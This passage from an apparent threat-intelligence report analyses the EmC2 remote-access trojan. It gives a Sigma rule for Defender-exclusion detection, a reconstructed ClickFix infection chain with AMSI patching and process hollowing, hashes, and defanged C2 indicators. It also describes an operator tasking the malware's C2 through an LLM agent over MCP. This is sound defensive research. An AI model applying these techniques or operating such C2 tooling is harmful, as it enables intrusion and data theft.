  JSON-RPC listener on `127.0.0.1:39711` (random loopback port if that bind fails) with a `GET /health` sibling, bound by `EmC2Client`. I
  only saw this on the controller and have no evidence infected endpoints run it, so treat it as a hunt
  for the operator's own console, not victim-side detection. Loopback MCP is also exposed by legitimate
  local AI and developer tools, so it is not malicious on its own: pair it with the `EmC2Client` process,
  the `C:\emc2` path or the `9922` autotest sink before alerting.

**One worked through to a full Sigma rule.** The Defender-exclusion case is the most portable, because
the exclusion lands in the Windows Defender Operational log (event 5007) regardless of how it was set, so
the rule does not depend on catching the command line. The other items follow the same shape:

```yaml
title: EmC2 operator-host setup: Defender exclusion for agent paths
id: b7f3e2a1-9c4d-4e6a-8f12-3d5a7c9e1b04
status: experimental
description: >
  Windows Defender exclusion covering the EmC2 install directory or artifacts, matching the operator
  setup.ps1 recovered from the open directory. Event 5007 fires however the exclusion is set (script,
  command line or API), so it does not miss `powershell -File setup.ps1`. Hunt candidate, not validated.
author: Navneet Raj
date: 2026/12/30
references:
  - hxxp://91.92.33[.]129:8080/
logsource:
  product: windows
  service: windefend
detection:
  selection:
    EventID: 5007
    NewValue|contains: '\Exclusions\Paths'
  selection_marker:
    NewValue|contains:
      - 'emc2'
      - 'EmC2Client'
  condition: selection and selection_marker
fields:
  - NewValue
  - OldValue
falsepositives:
  - Legitimate administrative AV-exclusion management
level: medium
```

**Event sources for the rest.** Scheduled task `emc2agentwatch`: Security 4698 (task created). The RDP
`PortNumber` move off 3389 and the firewall rule show up in Sysmon 13 (registry set) and 4657; the SSH-key
drop and `sshd` enable in Sysmon 1 / Security 4688 with command-line auditing. For the direct-command
path of any of these, PowerShell Script Block Logging (4104) captures the script body even when
process-creation logs only `-File <script>`.

**Limitation.** Every item here derives from operator-side setup scripts. On a victim the agent `.bin`
modules perform equivalent actions through API calls that need not spawn these command lines, so the
rules catch the manual/operator-setup path, not necessarily the packed agent.

## Reconstructed infection chain (based on recovered capabilities)

This chain is reconstructed from the stager definitions, workshop scripts and agent config I recovered,
not from a captured victim infection. I did not recover a victim-pasted command or any telemetry from an
infected host, so read the delivery steps as what the toolkit is built to do, not as a documented
timeline. Confidence is tagged per step.

1. ClickFix fake-verification lure (`imnotabotcheck[.]com` / `githublabs[.]com`): *unconfirmed delivery* (lure domains from the stager definitions; no artifact links them to the Japan ZIP)
2. Victim pastes the PowerShell one-liner via Win+R: *unconfirmed* (no victim-pasted command recovered; this is the ClickFix generator's intended flow)
3. `stage1` → AMSI patch → `stage2`: *reconstructed from the stager definitions*
4. Transacted hollowing into `svchost.exe`: *capability observed in the workshop* (`transactedhollow.ps1`); victim-side use reconstructed
5. EmC2 agent (.NET, obfuscated) executes: *reconstructed*
6. Agent beacons to the production C2 `172.93.215[.]222:8443` (MessagePack + AES over TLS): *endpoint observed in the build config*
7. Stealer loot is pushed to a Discord/Telegram webhook and the C2: *declared agent capability*

**Control plane (operator side):** an AI/LLM agent calls MCP tools on `EmC2.Client.Mcp.McpServerHost`, which runs inside the `EmC2Client` console at `91.92.33[.]129` and tasks the same production C2 that the agents beacon to.

## Hashes

| SHA-256 | File |
|---|---|
| `76d59d89e7d212b982e9d1a56e3262cfae6055e0b91af25d289856a327945566` | `EmC2Client.dll` (MVID `a1125387-…`) |
| `4eb69546fb933d1116eb9ea3966ab7d04b963b2011e2f8d3e66a902ee95cfb18` | JP lure ZIP `広告運用シミュレーションテンプレート_2026.zip` (40,814,067 B) |
| `004b99221d8ec37cb5bd58cc4242b8c9130ed459e035d7238805a07be6bbecc1` | ELF Mirai/Gafgyt/Hajime communicating with `91.92.33[.]129` (VT 34/69; link to operator unproven) |

## Key indicators (defanged)

- **Build/control:** `91.92.33[.]129` ports 8080 (opendir), 8443 (TLS C2, CN `WIN-PNVD3SAON7A`), 9922
  (telemetry sink), 58321, 1337 (RDP), 2222 (additional listener, service unconfirmed).
- **Production C2:** `172.93.215[.]222:8443` (DataWagon, US); sibling `172.93.215[.]118`.
- **Delivery:** `imnotabotcheck[.]com`, `githublabs[.]com`, `bluedolphin-ip[.]com` → `185.19.40[.]216`.
- **Vendor/crypter:** `azaleacontrol[.]biz`, `2cme.tpyrcorex[.]com` ("xerocrypt" reversed), vendor Tor
  mirror; hard-coded Xerocrypt `Authorization: Bearer` token in the DLL (value withheld).
- **Operator:** `45.141.235[.]151:1337`, `93.152.220[.]184` (`maxxxxx[.]co`); personas
  `maxxmine@proton[.]me`, `jokiestpunt@proton[.]me`; `testuotojas`; SSH key
  `administrator@WIN-PNVD3SAON7A`.

→ **[Full indicator list (defanged)](/assets/artifacts/blog3/emc2-iocs-full.md)** ·
**[Plugin/command inventory](/assets/artifacts/blog3/emc2-plugin-command-inventory.md)** ·
**[Stager definitions](/assets/artifacts/blog3/emc2-stager-definitions.yaml)**

## Observations vs. inferences

- **Observed:** opendir contents, ports, TLS cert CN, plugin/command-type names, the MCP namespace and
  its 13 tools, the 8 stager definitions, the `agentlist.ps1` live MCP call, the agent DB rows, the JP
  lure ZIP, the un-rebranded Azalea strings and `patch_plugins.ps1`.
- **Inferred (confidence):** EmC2 is a rebrand of commercial Azalea (high); it is a sold product run
  cracked here (high); the controller-side MCP plane was added by this operator, not the vendor (medium);
  the clusters are one operator (med-high, by provider/persona reuse); the campaign targets Japan
  (med-high, the lure ZIPs); delivery used the ClickFix generator (low / unproven, no linking artifact);
  Baltic-region operator (low-medium); the ELF bot shares the operator (low, same-IP only).
- **Not retained / unknown:** the agent binary and `.bin` plugin internals; the exact victim-facing lure
  page (cloaked); real victim count and provenance; whether the vendor or the operator stood up
  `172.93.215[.]222`.

## Peer cluster (not lineage)

EmC2 is one of several exposed modular .NET RAT-as-a-service frameworks that surfaced through 2026. I
compared its decompiled type and namespace layout against the other exposed frameworks I could find and
saw no shared code or build lineage, so I read it as a peer in a crowded market, not a descendant of any
of them. Independently, Seqrite Labs reported an unattributed
spear-phishing wave against Ukrainian government bodies delivering **Azalea Agent 1.21.3**, a
near-neighbour of this operator's agent core (**v1.21.15** in the plugin manifest; the `V1.13.3` in the
pack URIs is the controller client's version, not the agent's). Different customer, different targets, still
MaaS: independent confirmation that the Azalea agent has more than one operator, which supports reading
EmC2 as one customer of a commodity platform rather than a bespoke tool.

## References

- **Rubrik Zero Labs, "Azalea RAT: From Stealthy Loader to Full-System Control".** Base-family
  reporting; establishes Azalea as a sold MaaS controller with no MCP/AI plane in public coverage.
  <https://zerolabs.rubrik.com/blog/azalea-rat-stealthy-loader-full-system-control>
- **Point Wild, "How a Windows Batch Script Quietly Delivered AZALEA RAT".** Second-source on the family
  and its commercial model, including a recovered operator panel.
  <https://www.pointwild.com/threat-intelligence/how-a-windows-batch-script-quietly-delivered-azalea-rat/>
- **Seqrite Labs, "From Phishing Email to Azalea Agent".** Independent in-the-wild Azalea Agent 1.21.3
  deployment against Ukrainian government bodies; the peer-cluster evidence of multiple operators.
  <https://www.seqrite.com/blog/from-phishing-email-to-azalea-agent-uncovering-a-multi-stage-attack-on-ukrainian-government-bodies/>
- **Zscaler ThreatLabz, 2026 Mobile Report.** BTMOB RAT's C2 returning an attacker-run MCP service for
  AI model/skill lookup; prior art for commodity-RAT AI tooling, on the victim side.
  <https://www.zscaler.com/blogs/security-research/threatlabz-2026-mobile-report-how-ai-reshaping-android-malware>
- **Model Context Protocol specification.** The `tools/list` / `tools/call` JSON-RPC surface the
  embedded `McpServerHost` implements. <https://modelcontextprotocol.io>
- **CVE-2024-38193**, **CVE-2025-62215**, **CVE-2026-40369**, **CVE-2026-81963**. The four `run_privesc`
  keys not in the plugin manifest. <https://nvd.nist.gov/vuln/detail/CVE-2024-38193> ·
  <https://nvd.nist.gov/vuln/detail/CVE-2025-62215> · <https://nvd.nist.gov/vuln/detail/CVE-2026-40369> ·
  <https://nvd.nist.gov/vuln/detail/CVE-2026-81963>
- **Janjusevic, Baron Garcia, Kazerounian (Vectra AI), "Hiding in the AI Traffic: Abusing MCP for
  LLM-Powered Agentic Red Teaming".** Research design for MCP-based C2; the nearest public prior art on
  the operator side. <https://arxiv.org/abs/2511.15998>
- **RDAP / RIPE / ARIN** passive lookups (2026-12-25): registration and maintainer data for the hosts and
  domains above; these identify registrants and hosters, not the operator.
